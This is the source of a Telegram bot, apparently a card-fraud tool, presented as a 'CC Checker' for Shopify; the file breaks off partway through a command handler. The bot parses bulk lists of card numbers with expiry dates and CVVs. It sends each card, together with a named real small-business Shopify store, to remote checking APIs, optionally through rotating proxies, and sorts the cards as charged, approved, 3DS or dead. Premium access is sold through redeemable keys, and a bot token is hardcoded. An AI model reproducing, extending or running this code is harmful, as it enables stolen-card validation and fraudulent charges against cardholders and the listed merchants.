#!/usr/bin/env python3
"""
SHOPI_V8 — CC Checker Bot (telebot, stable)
Owner : @zyeleo  |  Chan: @zyeleos
"""
import asyncio, io, itertools, json, logging, os, random, re, sqlite3
import string, threading, time, uuid
from datetime import datetime, timezone, timedelta
from html import escape as _html_escape
from typing import Optional

import aiohttp
import requests
import telebot
from telebot import types

# ── config ───────────────────────────────────────────────────────────────────
BOT_TOKEN  = os.environ.get("BOT_TOKEN", "9239681137:AAEPOsxILPnKgt6TlqiCFrE3U1S8oVtE_uo")
ADMIN_IDS  = [int(x) for x in os.environ.get("ADMIN_IDS", "6566026385").split(",") if x.strip().isdigit()]
BOT_NAME   = "SHOPI_V8"
OWNER_TG   = "@zyeleo"
OWNER_CHAN = "@zyeleos"

API_TIMEOUT         = 60
MAX_THREADS         = 10
BULK_CHUNK          = 10_000
ERROR_RETRY_COUNT   = 3
ERROR_RETRY_DELAY   = 0.6
PROXY_PROBE_URL     = "https://api.ipify.org"
PROXY_PROBE_TIMEOUT = 8
PROXY_PROBE_PASSES  = 5
PROXY_SWEEP_SECS    = 3600
IST                 = timezone(timedelta(hours=5, minutes=30))

WELCOME_KEY_PLAN  = "premium"
WELCOME_KEY_DAYS  = 1
WELCOME_KEY_MAX_U = 1

F_SITES = "sites.json"
F_APIS  = "api.json"
F_PROXY = "proxy.json"

SEED_APIS = [
    "https://zyeleo-api.onrender.com", "https://zyeleo-api-1.onrender.com",
    "https://zyeleo-api-1-mslc.onrender.com", "https://zyeleo-api-3.onrender.com",
    "https://zyeleo-api-4.onrender.com", "https://zyeleo-api-5.onrender.com",
    "https://zyeleo-api-6.onrender.com", "https://zyeleo-api-7.onrender.com",
    "https://zyeleo-api-8.onrender.com", "https://zyeleo-api-9.onrender.com",
    "https://zyeleo-api-10.onrender.com", "https://zyeleo-api-11.onrender.com",
    "https://zyeleo-api-12.onrender.com", "https://zyeleo-api2.onrender.com",
    "https://zyeleo-api3.onrender.com",
]

SEED_SITES = [
    "https://bookshelfthomasville.com", "https://cboystv.com",
    "https://askunclejack.com", "https://aprimitiveplacemagazine.com",
    "https://clumpies.com", "https://christ-in-youth.myshopify.com",
    "https://crownline-apparel.myshopify.com", "https://eclipsegrafx.myshopify.com",
    "https://coronadobrewing.com", "https://erikakellybooks.com",
    "https://goddess-creations-8093.myshopify.com", "https://ezrapress.ca",
    "https://ipibooks.com", "https://jauntcoffee.com", "https://just-t.com",
    "https://impactgel.com", "https://lilsweettreat.com", "https://makeup101.com",
    "https://mama-meals.com", "https://magneticjewelrysupply.myshopify.com",
    "https://momoslimes.com", "https://nicolefiorina.com",
    "https://sandiegowavefc.store", "https://recapmasonjars.com",
    "https://picapicatx.com",
]

# ── logging ──────────────────────────────────────────────────────────────────
logging.basicConfig(format="%(asctime)s [%(levelname)s] %(message)s", level=logging.INFO)
log = logging.getLogger(__name__)

# ── file persistence ─────────────────────────────────────────────────────────
_flocks = {F_SITES: threading.Lock(), F_APIS: threading.Lock(), F_PROXY: threading.Lock()}

def _read_lines(p):
    try:
        if not os.path.exists(p): return []
        with open(p, "r", encoding="utf-8") as f:
            return [l.strip() for l in f if l.strip()]
    except Exception: return []

def _write_lines(p, lines):
    try:
        tmp = p + ".tmp"
        with open(tmp, "w", encoding="utf-8") as f:
            for l in lines: f.write(l + "\n")
        os.replace(tmp, p)
    except Exception as e: log.warning(f"_write {p}: {e}")

def _append_line(p, line):
    line = (line or "").strip()
    if not line: return False
    with _flocks[p]:
        ex = _read_lines(p)
        if line in ex: return False
        ex.append(line); _write_lines(p, ex); return True

def _remove_line(p, line):
    with _flocks[p]:
        ex = _read_lines(p)
        if line not in ex: return False
        _write_lines(p, [x for x in ex if x != line]); return True

def _seed():
    if not os.path.exists(F_SITES) or not _read_lines(F_SITES): _write_lines(F_SITES, SEED_SITES)
    if not os.path.exists(F_APIS) or not _read_lines(F_APIS): _write_lines(F_APIS, SEED_APIS)
    if not os.path.exists(F_PROXY): _write_lines(F_PROXY, [])

_seed()

# ── small caps + ui ──────────────────────────────────────────────────────────
SMALL_CAPS = str.maketrans({
    'a':'ᴀ','b':'ʙ','c':'ᴄ','d':'ᴅ','e':'ᴇ','f':'ꜰ','g':'ɢ','h':'ʜ','i':'ɪ',
    'j':'ᴊ','k':'ᴋ','l':'ʟ','m':'ᴍ','n':'ɴ','o':'ᴏ','p':'ᴘ','q':'ǫ','r':'ʀ',
    's':'ꜱ','t':'ᴛ','u':'ᴜ','v':'ᴠ','w':'ᴡ','x':'x','y':'ʏ','z':'ᴢ',
    'A':'ᴀ','B':'ʙ','C':'ᴄ','D':'ᴅ','E':'ᴇ','F':'ꜰ','G':'ɢ','H':'ʜ','I':'ɪ',
    'J':'ᴊ','K':'ᴋ','L':'ʟ','M':'ᴍ','N':'ɴ','O':'ᴏ','P':'ᴘ','Q':'ǫ','R':'ʀ',
    'S':'ꜱ','T':'ᴛ','U':'ᴜ','V':'ᴠ','W':'ᴡ','X':'x','Y':'ʏ','Z':'ᴢ',
})
def to_styled(t): return _html_escape(t.translate(SMALL_CAPS))

class Btn(types.InlineKeyboardButton):
    def __init__(self, *a, style="", **k):
        super().__init__(*a, **k)
        if style: self._style = style
    def to_dict(self):
        d = super().to_dict()
        if getattr(self, "_style", ""): d["style"] = self._style
        return d

D1 = "━━━━━━━━━━━━━━━━━━━━"
D2 = "────────────────────"

def panel(title, body, footer=""):
    L = [f"<blockquote><b>{D1}", f"⚡ {title}", f"{D1}", body]
    if footer: L += [D2, footer]
    L.append(f"{D1}</b></blockquote>")
    return "\n".join(L)

def ist_now(): return datetime.now(IST).strftime("%I:%M:%S %p IST")
def ist_elapsed(ts):
    try:
        s = max(0, int(time.time()) - int(ts or 0))
        return f"{s//3600:02d}:{(s%3600)//60:02d}:{s%60:02d}"
    except Exception: return "00:00:00"

# ── db ───────────────────────────────────────────────────────────────────────
DB = "shopii_v8.db"
_dbl = threading.Lock()

def dbc():
    c = sqlite3.connect(DB, check_same_thread=False, timeout=30)
    c.row_factory = sqlite3.Row
    return c

def db_init():
    with dbc() as c:
        c.executescript("""
        CREATE TABLE IF NOT EXISTS users (
            uid INTEGER PRIMARY KEY, username TEXT,
            plan TEXT DEFAULT 'free', expires INTEGER DEFAULT 0, created INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS keys (
            key TEXT PRIMARY KEY, plan TEXT, days INTEGER, max_users INTEGER,
            used INTEGER DEFAULT 0, created_by INTEGER, created INTEGER
        );
        CREATE TABLE IF NOT EXISTS key_redeems (
            key TEXT, uid INTEGER, ts INTEGER, PRIMARY KEY(key, uid)
        );
        CREATE TABLE IF NOT EXISTS sessions (
            uid INTEGER PRIMARY KEY,
            checked INTEGER DEFAULT 0, approved INTEGER DEFAULT 0,
            charged INTEGER DEFAULT 0, threeds INTEGER DEFAULT 0,
            dead INTEGER DEFAULT 0, errors INTEGER DEFAULT 0,
            start_ts INTEGER DEFAULT 0, active INTEGER DEFAULT 0,
            msg_id INTEGER DEFAULT 0, chat_id INTEGER DEFAULT 0
        );
        CREATE TABLE IF NOT EXISTS usage (
            uid INTEGER, date TEXT, bulk INTEGER DEFAULT 0, single INTEGER DEFAULT 0,
            PRIMARY KEY(uid,date)
        );
        CREATE TABLE IF NOT EXISTS bin_cache (b6 TEXT PRIMARY KEY, info TEXT, ts INTEGER);
        """)

db_init()

def db_upsert_user(uid, u):
    try:
        with _dbl, dbc() as c:
            c.execute("""INSERT INTO users(uid,username,created) VALUES(?,?,?)
                         ON CONFLICT(uid) DO UPDATE SET username=excluded.username""",
                      (uid, u or str(uid), int(time.time())))
    except Exception: pass

def db_get_user(uid):
    try:
        with dbc() as c: return c.execute("SELECT * FROM users WHERE uid=?", (uid,)).fetchone()
    except Exception: return None

def db_set_plan(uid, plan, days):
    try:
        with _dbl, dbc() as c:
            c.execute("UPDATE users SET plan=?,expires=? WHERE uid=?",
                      (plan, int(time.time()) + days*86400, uid))
    except Exception: pass

def db_is_premium(uid):
    try:
        if uid in ADMIN_IDS: return True
        u = db_get_user(uid)
        if not u: return False
        return u["plan"] in ("premium","admin") and (u["expires"]==0 or u["expires"]>int(time.time()))
    except Exception: return False

def db_plan_label(uid):
    try:
        if uid in ADMIN_IDS: return "👑 Aᴅᴍɪɴ"
        u = db_get_user(uid)
        if u and u["plan"] in ("premium","admin") and (u["expires"]==0 or u["expires"]>int(time.time())):
            return "💎 Pʀᴇᴍɪᴜᴍ"
    except Exception: pass
    return "🆓 Fʀᴇᴇ"

def db_save_key(k, plan, days, mx, uid):
    try:
        with _dbl, dbc() as c:
            c.execute("INSERT INTO keys VALUES(?,?,?,?,0,?,?)",
                      (k,plan,days,mx,uid,int(time.time())))
    except Exception: pass

def db_redeem_key(key, uid):
    try:
        with _dbl, dbc() as c:
            row = c.execute("SELECT * FROM keys WHERE key=?", (key,)).fetchone()
            if not row: return None, "invalid"
            if c.execute("SELECT 1 FROM key_redeems WHERE key=? AND uid=?", (key, uid)).fetchone():
                return None, "already"
            used = c.execute("SELECT COUNT(*) FROM key_redeems WHERE key=?", (key,)).fetchone()[0]
            if used >= row["max_users"]: return None, "used"
            c.execute("INSERT INTO key_redeems(key,uid,ts) VALUES(?,?,?)", (key,uid,int(time.time())))
            c.execute("UPDATE keys SET used=used+1 WHERE key=?", (key,))
            return dict(row), "ok"
    except Exception: return None, "error"

def db_gen_welcome_key(uid):
    try:
        with _dbl, dbc() as c:
            if c.execute("SELECT 1 FROM key_redeems WHERE uid=?", (uid,)).fetchone():
                return None
            k = f"SOLO-{''.join(random.choices(string.ascii_uppercase+string.digits, k=8))}-{WELCOME_KEY_DAYS}D-{WELCOME_KEY_MAX_U}U"
            c.execute("INSERT INTO keys VALUES(?,?,?,?,0,?,?)",
                      (k, WELCOME_KEY_PLAN, WELCOME_KEY_DAYS, WELCOME_KEY_MAX_U, 0, int(time.time())))
            return k
    except Exception: return None

def db_session_init(uid, cid, mid):
    try:
        with _dbl, dbc() as c:
            c.execute("""INSERT INTO sessions(uid,checked,approved,charged,threeds,dead,errors,start_ts,active,msg_id,chat_id)
                         VALUES(?,0,0,0,0,0,0,?,1,?,?)
                         ON CONFLICT(uid) DO UPDATE SET
                         checked=0,approved=0,charged=0,threeds=0,dead=0,errors=0,
                         start_ts=excluded.start_ts,active=1,msg_id=excluded.msg_id,chat_id=excluded.chat_id""",
                      (uid,int(time.time()),mid,cid))
    except Exception: pass

def db_session_tick(uid, f):
    try:
        with _dbl, dbc() as c:
            c.execute(f"UPDATE sessions SET {f}={f}+1,checked=checked+1 WHERE uid=?", (uid,))
    except Exception: pass

def db_session_close(uid):
    try:
        with _dbl, dbc() as c:
            c.execute("UPDATE sessions SET active=0 WHERE uid=?", (uid,))
    except Exception: pass

def db_session_get(uid):
    try:
        with dbc() as c: return c.execute("SELECT * FROM sessions WHERE uid=?", (uid,)).fetchone()
    except Exception: return None

def db_stats():
    try:
        with dbc() as c:
            tu = c.execute("SELECT COUNT(*) FROM users").fetchone()[0]
            tp = c.execute("SELECT COUNT(*) FROM users WHERE plan='premium' AND expires>?",
                           (int(time.time()),)).fetchone()[0]
            tk = c.execute("SELECT COUNT(*) FROM keys").fetchone()[0]
        return tu, tp, tk
    except Exception: return 0,0,0

def db_all_users():
    try:
        with dbc() as c:
            return c.execute("SELECT uid,username,plan,expires FROM users ORDER BY created DESC LIMIT 50").fetchall()
    except Exception: return []

def db_all_uids():
    try:
        with dbc() as c: return [r["uid"] for r in c.execute("SELECT uid FROM users").fetchall()]
    except Exception: return []

def db_bin_get(b6):
    try:
        with dbc() as c:
            r = c.execute("SELECT info, ts FROM bin_cache WHERE b6=?", (b6,)).fetchone()
            if r and (time.time()-r["ts"]) < 86400*7: return r["info"]
    except Exception: pass
    return None

def db_bin_set(b6, info):
    try:
        with _dbl, dbc() as c:
            c.execute("INSERT OR REPLACE INTO bin_cache(b6,info,ts) VALUES(?,?,?)",
                      (b6, info, int(time.time())))
    except Exception: pass

# ── runtime ──────────────────────────────────────────────────────────────────
_api_lock  = threading.Lock()
_site_lock = threading.Lock()
_api_cycle = None
_site_cycle = None
_bulk_active: dict = {}
_bulk_stop:   dict = {}
_user_state:  dict = {}
_api_alive:   dict = {}
_api_fails:   dict = {}

def _refresh_api():
    global _api_cycle
    with _api_lock:
        urls = [u for u in _read_lines(F_APIS) if _api_alive.get(u, True)]
        _api_cycle = itertools.cycle(urls) if urls else None

def _next_api():
    with _api_lock:
        if _api_cycle is None: _refresh_api()
        try: return next(_api_cycle) if _api_cycle else ""
        except StopIteration: return ""

def _refresh_site():
    global _site_cycle
    with _site_lock:
        urls = _read_lines(F_SITES)
        _site_cycle = itertools.cycle(urls) if urls else None

def _next_site():
    with _site_lock:
        if _site_cycle is None: _refresh_site()
        try: return next(_site_cycle) if _site_cycle else ""
        except StopIteration: return ""

for u in _read_lines(F_APIS):
    _api_alive.setdefault(u, True); _api_fails.setdefault(u, 0)
_refresh_api(); _refresh_site()

# ── proxy ────────────────────────────────────────────────────────────────────
def normalise_proxy(raw):
    raw = (raw or "").strip()
    if not raw: return ""
    if re.match(r"^[a-z]+://", raw, re.I): return raw
    if "@" in raw: return "http://" + raw
    parts = raw.split(":")
    if len(parts) == 4: return f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
    if len(parts) == 2: return "http://" + raw
    return raw

async def _probe_proxy_once(p):
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=PROXY_PROBE_TIMEOUT)) as s:
            async with s.get(PROXY_PROBE_URL, proxy=p) as r:
                return 200 <= r.status < 300
    except Exception: return False

async def _probe_proxy(p):
    ok = 0
    for _ in range(PROXY_PROBE_PASSES):
        if await _probe_proxy_once(p): ok += 1
        await asyncio.sleep(0.15)
    return ok >= 3

# ── bin ──────────────────────────────────────────────────────────────────────
def _extract_b6(t):
    if not t: return ""
    t = t.strip()
    cand = re.split(r"[|\s:/]+", t)[0].strip()
    if cand.isdigit() and 6 <= len(cand) <= 19: return cand[:6]
    m = re.search(r"\d{6,19}", t)
    return m.group(0)[:6] if m else ""

async def _lookup_bin(b6):
    b6 = b6[:6]
    if not b6.isdigit() or len(b6) < 6: return "Invalid BIN"
    cached = db_bin_get(b6)
    if cached: return cached
    for u in (f"https://lookup.binlist.net/{b6}", f"https://bins.antipublic.cc/bins/{b6}"):
        try:
            async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=6)) as s:
                async with s.get(u, headers={"Accept-Version":"3","User-Agent":"Mozilla/5.0"}) as r:
                    if r.status != 200: continue
                    d = await r.json(content_type=None)
                    if not d: continue
                    scheme = (d.get("scheme") or d.get("brand") or "").upper()
                    bank   = (d.get("bank") or {}).get("name","") if isinstance(d.get("bank"), dict) else (d.get("bank","") or "")
                    country= (d.get("country") or {}).get("name","") if isinstance(d.get("country"), dict) else (d.get("country","") or "")
                    emoji  = (d.get("country") or {}).get("emoji","") if isinstance(d.get("country"), dict) else ""
                    bits = [x for x in [scheme, (d.get("brand") or "").title(), bank, country, emoji] if x]
                    info = " ▸ ".join(bits) or "Unknown"
                    db_bin_set(b6, info); return info
        except Exception: continue
    return "Unknown"

# ── api calls ────────────────────────────────────────────────────────────────
async def call_shopify(cc, site, proxy="", stop=None):
    for attempt in range(3):
        if stop and stop.is_set(): return {"Response":"STOPPED","Status":"false"}
        api = _next_api()
        if not api: return {"Response":"NO_API","Status":"false"}
        payload = {"cc":cc,"site":site}
        if proxy: payload["proxy"] = proxy
        try:
            async with aiohttp.ClientSession() as s:
                async with s.post(api.rstrip("/")+"/shopii", json=payload,
                                  timeout=aiohttp.ClientTimeout(total=API_TIMEOUT)) as r:
                    try: d = await r.json(content_type=None)
                    except Exception: d = {"Response":f"HTTP_{r.status}","Status":"false"}
                    k = classify(d)
                    if k == "error":
                        _api_alive[api] = False
                        _api_fails[api] = _api_fails.get(api,0)+1
                        _refresh_api()
                        if attempt < 2: continue
                    else:
                        _api_alive[api] = True
                        _api_fails[api] = 0
                    return d
        except Exception:
            _api_alive[api] = False
            _api_fails[api] = _api_fails.get(api,0)+1
            _refresh_api()
            if attempt < 2: continue
            return {"Response":"NET_ERROR","Status":"false"}
    return {"Response":"FAILED","Status":"false"}

def classify(r):
    resp = r.get("Response",""); st = r.get("Status","false")
    if st == "true" or resp in ("ORDER_PAID","CHARGED","PAYMENT_SUCCESSFUL"): return "charged"
    if resp in ("APPROVED","INSUFFICIENT_FUNDS"): return "approved"
    if resp in ("3DS_REQUIRED","THREE_D_SECURE","AUTHENTICATION_REQUIRED"): return "threeds"
    if any(x in resp for x in ("ERROR","TIMEOUT","NET_","FAILED","NO_API","NO_PRODUCTS","HTTP_","STOPPED")): return "error"
    return "declined"

# ── card parser ──────────────────────────────────────────────────────────────
def parse_card(t):
    parts = re.split(r"[|\s:/]+", (t or "").strip())
    if len(parts) < 4 or not (13 <= len(parts[0]) <= 19 and parts[0].isdigit()): return None
    return f"{parts[0]}|{parts[1]}|{parts[2]}|{parts[3]}"

def parse_cards(t):
    return [c for c in (parse_card(l.strip()) for l in (t or "").splitlines()) if c]

# ── builders ─────────────────────────────────────────────────────────────────
def _fmt_price(p, c):
    if p in (None, ""): return ""
    try: return f"{float(p):.2f} {c or ''}".strip()
    except (ValueError, TypeError): return f"{p} {c or ''}".strip()

def build_dashboard(uname, uid, total, done, s, last_cc, last_resp, last_site,
                    last_price=None, last_currency=""):
    pct  = f"{(done/total*100):.1f}" if total else "0.0"
    elap = ist_elapsed(s["start_ts"] if s else 0)
    site_short = (last_site or "—").replace("https://","").replace("http://","")[:36]
    status = "✅ Dᴏɴᴇ" if done >= total else "🔄 Cʜᴇᴄᴋɪɴɢ..."
    price_line = _fmt_price(last_price, last_currency) or "—"
    body = (
        f"◈ Sᴛᴀᴛᴜꜱ  ▸ {status}\n{D2}\n"
        f"◈ Pʀᴏɢʀᴇꜱꜱ ▸ {pct}% | {done}/{total}\n"
        f"◈ Sɪᴛᴇ    ▸ <code>{site_short}</code>\n"
        f"◈ Pʀɪᴄᴇ   ▸ <b>{price_line}</b>\n"
        f"◈ Cᴄ      ▸ <code>{last_cc}</code>\n"
        f"◈ Rᴇꜱ     ▸ {last_resp}\n{D2}\n"
        f"✅ Aᴘᴘʀᴏᴠᴇᴅ ▸ {s['approved'] if s else 0}\n"
        f"💎 Cʜᴀʀɢᴇᴅ  ▸ {s['charged'] if s else 0}\n"
        f"🟡 3Dꜱ      ▸ {s['threeds'] if s else 0}\n"
        f"❌ Dᴇᴀᴅ     ▸ {s['dead'] if s else 0}\n"
        f"⚠️ Eʀʀᴏʀꜱ   ▸ {s['errors'] if s else 0}\n{D2}\n"
        f"⏱ Tɪᴍᴇ    ▸ {ist_now()} ({elap})"
    )
    return panel("CC Cʜᴇᴄᴋᴇʀ — SHOPIFY", body,
                 f"👤 @{uname}  [{db_plan_label(uid)}]  •  🤖 {BOT_NAME}")

def build_hit(uname, uid, cc, res, kind, bin_info):
    icon  = {"charged":"💎","approved":"✅","threeds":"🟡"}.get(kind,"⚪")
    label = {"charged":"Cʜᴀʀɢᴇᴅ 💎","approved":"Aᴘᴘʀᴏᴠᴇᴅ ✅","threeds":"3Dꜱ Rᴇǫ 🟡"}.get(kind,"Lɪᴠᴇ ✅")
    resp  = res.get("Response","?")
    price = res.get("Price","") or ""; curr = res.get("Currency","") or ""
    gl    = f"{res.get('Gateway','Shopify')} ▸ {price} {curr}".strip() if price else res.get('Gateway','Shopify')
    body = (f"💳 <code>{cc}</code>\n{D2}\n"
            f"◈ Gᴀᴛᴇ  ▸ {gl}\n◈ Rᴇꜱᴘ  ▸ <b>{resp}</b>\n"
            f"◈ Bɪɴ   ▸ {bin_info}\n{D2}\n⏱ {ist_now()}")
    return panel(f"{icon} {label}", body,
                 f"👤 @{uname} [{db_plan_label(uid)}] • 🤖 {BOT_NAME}")

def build_results(uname, uid, total, start_ts, charged, approved, threeds, dead, err):
    sep  = "═"*55
    lines = [sep, f"  {BOT_NAME} — RESULTS", sep,
             f"Date    : {datetime.now(IST).strftime('%Y-%m-%d %I:%M %p IST')}",
             f"Elapsed : {ist_elapsed(start_ts)}",
             f"User    : @{uname} ({uid}) [{db_plan_label(uid)}]", "─"*55,
             f"Total   : {total}",
             f"Charged : {len(charged)}",
             f"Approved: {len(approved)}",
             f"3DS     : {len(threeds)}",
             f"Dead    : {len(dead)}",
             f"Errors  : {len(err)}", sep, ""]
    def sec(t, items):
        lines.append(f"── {t} ({len(items)}) ──")
        lines.extend(["  " + i for i in items] if items else ["  (none)"])
        lines.append("")
    sec("💎 CHARGED",  charged)
    sec("✅ APPROVED", approved)
    sec("🟡 3DS",      threeds)
    sec("❌ DEAD",     dead)
    sec("⚠️ ERRORS",  err)
    lines += [sep, f"  {BOT_NAME} • {OWNER_TG}", sep]
    return "\n".join(lines)

# ── keyboards ────────────────────────────────────────────────────────────────
def kb_main(uid):
    rows = []
    if uid in ADMIN_IDS:
        rows.append([Btn("👑 Aᴅᴍɪɴ Pᴀɴᴇʟ", style="danger", callback_data="adm_panel")])
    rows += [
        [Btn("🔍 Cʜᴇᴄᴋᴇʀ", style="primary", callback_data="menu_checker"),
         Btn("💎 Bᴜʏ Pʀᴇᴍɪᴜᴍ", style="success", callback_data="menu_buy")],
        [Btn("🛠️ Tᴏᴏʟꜱ", style="primary", callback_data="menu_tools"),
         Btn("📊 Sᴛᴀᴛꜱ", style="primary", callback_data="menu_stats")],
        [Btn("📢 Cʜᴀɴɴᴇʟ", style="primary", url=f"https://t.me/{OWNER_CHAN.lstrip('@')}"),
         Btn("🆘 Sᴜᴘᴘᴏʀᴛ", style="primary", url=f"https://t.me/{OWNER_TG.lstrip('@')}")],
    ]
    return types.InlineKeyboardMarkup(rows)

def kb_checker():
    return types.InlineKeyboardMarkup([
        [Btn("🛒 Sʜᴏᴘɪꜰʏ Gᴀᴛᴇ", style="success", callback_data="gate_shopify")],
        [Btn("🔙 Bᴀᴄᴋ", style="danger", callback_data="menu_main")],
    ])

def kb_site():
    return types.InlineKeyboardMarkup([
        [Btn("🤖 Bᴏᴛ Sɪᴛᴇꜱ", callback_data="site_bot"),
         Btn("🔗 Cᴜꜱᴛᴏᴍ Sɪᴛᴇ", callback_data="site_custom")],
        [Btn("🔙 Bᴀᴄᴋ", style="danger", callback_data="menu_checker")],
    ])

def kb_proxy():
    b = [[Btn("✅ Wɪᴛʜ Pʀᴏxʏ", style="success", callback_data="pxy_yes")]]
    if _read_lines(F_PROXY):
        b[0].append(Btn("🚫 Nᴏ Pʀᴏxʏ", style="danger", callback_data="pxy_no"))
    else:
        b[0] = [Btn("🚫 Nᴏ Pʀᴏxʏ", style="danger", callback_data="pxy_no")]
    b.append([Btn("🔙 Bᴀᴄᴋ", style="danger", callback_data="site_mode_back")])
    return types.InlineKeyboardMarkup(b)

def kb_stop(uid):
    return types.InlineKeyboardMarkup([
        [Btn("⛔ Sᴛᴏᴘ Cʜᴇᴄᴋɪɴɢ", style="danger", callback_data=f"stop_{uid}")]
    ])

def kb_done():
    return types.InlineKeyboardMarkup([
        [Btn("✅ Cᴏᴍᴘʟᴇᴛᴇᴅ", style="success", callback_data="noop"),
         Btn("🏠 Mᴇɴᴜ", style="primary", callback_data="menu_main")]
    ])

def kb_admin():
    return types.InlineKeyboardMarkup([
        [Btn("👥 Uꜱᴇʀꜱ", callback_data="adm_users"),
         Btn("🔑 Kᴇʏꜱ", callback_data="adm_keys")],
        [Btn("🌐 Pʀᴏxɪᴇꜱ", callback_data="adm_proxies"),
         Btn("🔗 Sɪᴛᴇꜱ", callback_data="adm_sites")],
        [Btn("📡 Aᴘɪꜱ", callback_data="adm_apis"),
         Btn("📢 Bʀᴏᴀᴅᴄᴀꜱᴛ", callback_data="adm_bc")],
        [Btn("🏠 Mᴇɴᴜ", style="danger", callback_data="menu_main")],
    ])

def kb_back(t="menu_main"):
    return types.InlineKeyboardMarkup([[Btn("🔙 Bᴀᴄᴋ", style="danger", callback_data=t)]])

# ── bot ──────────────────────────────────────────────────────────────────────
bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML", threaded=True)

def guard_premium(m):
    uid = m.from_user.id
    db_upsert_user(uid, m.from_user.username)
    if db_is_premium(uid): return True
    bot.reply_to(m, panel("🔒 Pʀᴇᴍɪᴜᴍ Rᴇǫᴜɪʀᴇᴅ",
        f"◈ /redeem KEY\n◈ Bᴜʏ ᴀᴛ {OWNER_TG}", f"🤖 {BOT_NAME}"))
    return False

def guard_admin(m):
    if m.from_user.id in ADMIN_IDS: return True
    bot.reply_to(m, "🚫 <b>Aᴅᴍɪɴ Oɴʟʏ.</b>")
    return False

# ── /start ───────────────────────────────────────────────────────────────────
@bot.message_handler(commands=["start","help"])
def cmd_start(m):
    try:
        uid   = m.from_user.id
        uname = m.from_user.username or str(uid)
        is_new = db_get_user(uid) is None
        db_upsert_user(uid, uname)

        wline = ""
        if is_new:
            k = db_gen_welcome_key(uid)
            if k:
                row, st = db_redeem_key(k, uid)
                if st == "ok":
                    db_set_plan(uid, row["plan"], row["days"])
                    wline = f"🎁 Wᴇʟᴄᴏᴍᴇ Kᴇʏ ▸ <code>{k}</code>\n{D2}\n"

        body = (f"◈ Uꜱᴇʀ   ▸ @{uname}\n◈ Pʟᴀɴ   ▸ {db_plan_label(uid)}\n{D2}\n"
                f"{wline}◈ /chk  ▸ Sʜᴏᴘɪꜰʏ\n◈ /bin  ▸ Bɪɴ Lᴏᴏᴋᴜᴘ\n"
                f"◈ /mykey ▸ Rᴇᴅᴇᴇᴍᴇᴅ Kᴇʏꜱ\n{D2}\n"
                f"◈ Oᴡɴᴇʀ ▸ {OWNER_TG}")
        bot.send_message(m.chat.id, panel(f"⚡ Wᴇʟᴄᴏᴍᴇ ᴛᴏ {BOT_NAME}", body,
                        "👇 Sᴇʟᴇᴄᴛ ᴀɴ ᴏᴘᴛɪᴏɴ ʙᴇʟᴏᴡ"), reply_markup=kb_main(uid))
    except Exception as e:
        log.warning(f"start: {e}")

# ── /redeem /mykey ───────────────────────────────────────────────────────────
@bot.message_handler(commands=["redeem"])
def cmd_redeem(m):
    try:
        uid = m.from_user.id
        db_upsert_user(uid, m.from_user.username)
        p = m.text.strip().split()
        if len(p) < 2:
            bot.reply_to(m, panel("🔑 Rᴇᴅᴇᴇᴍ", "◈ /redeem KEY")); return
        key = p[1].strip().upper()
        row, st = db_redeem_key(key, uid)
        if st == "invalid": bot.reply_to(m, panel("❌ Iɴᴠᴀʟɪᴅ", f"<code>{key}</code> ɴᴏᴛ ꜰᴏᴜɴᴅ")); return
        if st == "already": bot.reply_to(m, panel("❌ Aʟʀᴇᴀᴅʏ", "Yᴏᴜ ᴀʟʀᴇᴀᴅʏ ʀᴇᴅᴇᴇᴍᴇᴅ")); return
        if st == "used":    bot.reply_to(m, panel("❌ Uꜱᴇᴅ", "Tʜɪꜱ ᴋᴇʏ ɪꜱ ᴜꜱᴇᴅ")); return
        if st == "error":   bot.reply_to(m, panel("❌ Eʀʀᴏʀ", "Try again")); return
        db_set_plan(uid, row["plan"], row["days"])
        bot.reply_to(m, panel("✅ Rᴇᴅᴇᴇᴍᴇᴅ",
            f"◈ Pʟᴀɴ ▸ {row['plan']}\n◈ Dᴀʏꜱ ▸ {row['days']}"))
    except Exception as e: log.warning(f"redeem: {e}")

@bot.message_handler(commands=["mykey"])
def cmd_mykey(m):
    try:
        uid = m.from_user.id
        db_upsert_user(uid, m.from_user.username)
        with dbc() as c:
            rows = c.execute("""SELECT k.key, k.plan, k.days FROM key_redeems r
                                JOIN keys k ON k.key=r.key WHERE r.uid=?""", (uid,)).fetchall()
        if not rows: bot.reply_to(m, panel("🔑 Kᴇʏꜱ", "None ʀᴇᴅᴇᴇᴍᴇᴅ ʏᴇᴛ")); return
        L = [f"<code>{r['key']}</code> ▸ {r['plan']} {r['days']}d" for r in rows]
        bot.reply_to(m, panel(f"🔑 Mʏ Kᴇʏꜱ ({len(rows)})", "\n".join(L)))
    except Exception as e: log.warning(f"mykey: {e}")

# ── /chk ─────────────────────────────────────────────────────────────────────
@bot.message_handler(commands=["chk"])
def cmd_chk(m):
    try:
        if not guard_premium(m): return
        uid = m.from_user.id
        p = m.text.strip().split(maxsplit=1)
        if len(p) > 1:
            c = parse_card(p[1])
            if c:
                _user_state[uid] = {"cards":[c]}
                bot.reply_to(m, panel("🛒 Sɪᴛᴇ", "Cʜᴏᴏꜱᴇ ꜱɪᴛᴇ:"), reply_markup=kb_site()); return
        if m.reply_to_message:
            rm = m.reply_to_message
            if rm.document:
                w = bot.reply_to(m, "⏳ Rᴇᴀᴅɪɴɢ…")
                fi = bot.get_file(rm.document.file_id)
                raw = bot.download_file(fi.file_path).decode("utf-8", errors="ignore")
                cards = parse_cards(raw)
                if not cards:
                    bot.edit_message_text("❌ Nᴏ ᴄᴀʀᴅꜱ.", m.chat.id, w.message_id); return
                if len(cards) > BULK_CHUNK:
                    excess = len(cards) - BULK_CHUNK
                    over = cards[BULK_CHUNK:]; cards = cards[:BULK_CHUNK]
                    bot.send_document(m.chat.id,
                        io.BytesIO("\n".join(over).encode()),
                        visible_file_name=f"remaining_{excess}.txt",
                        caption=panel("📦 Rᴇᴍᴀɪɴɪɴɢ", f"{excess} ᴄᴀʀᴅꜱ ʙᴀᴄᴋ"))
                _user_state[uid] = {"cards":cards}
                bot.edit_message_text(panel("🛒 Sɪᴛᴇ", f"{len(cards)} ᴄᴀʀᴅꜱ. Cʜᴏᴏꜱᴇ:"),
                    m.chat.id, w.message_id, reply_markup=kb_site()); return
            elif rm.text:
                cards = parse_cards(rm.text)
                if cards:
                    _user_state[uid] = {"cards":cards}
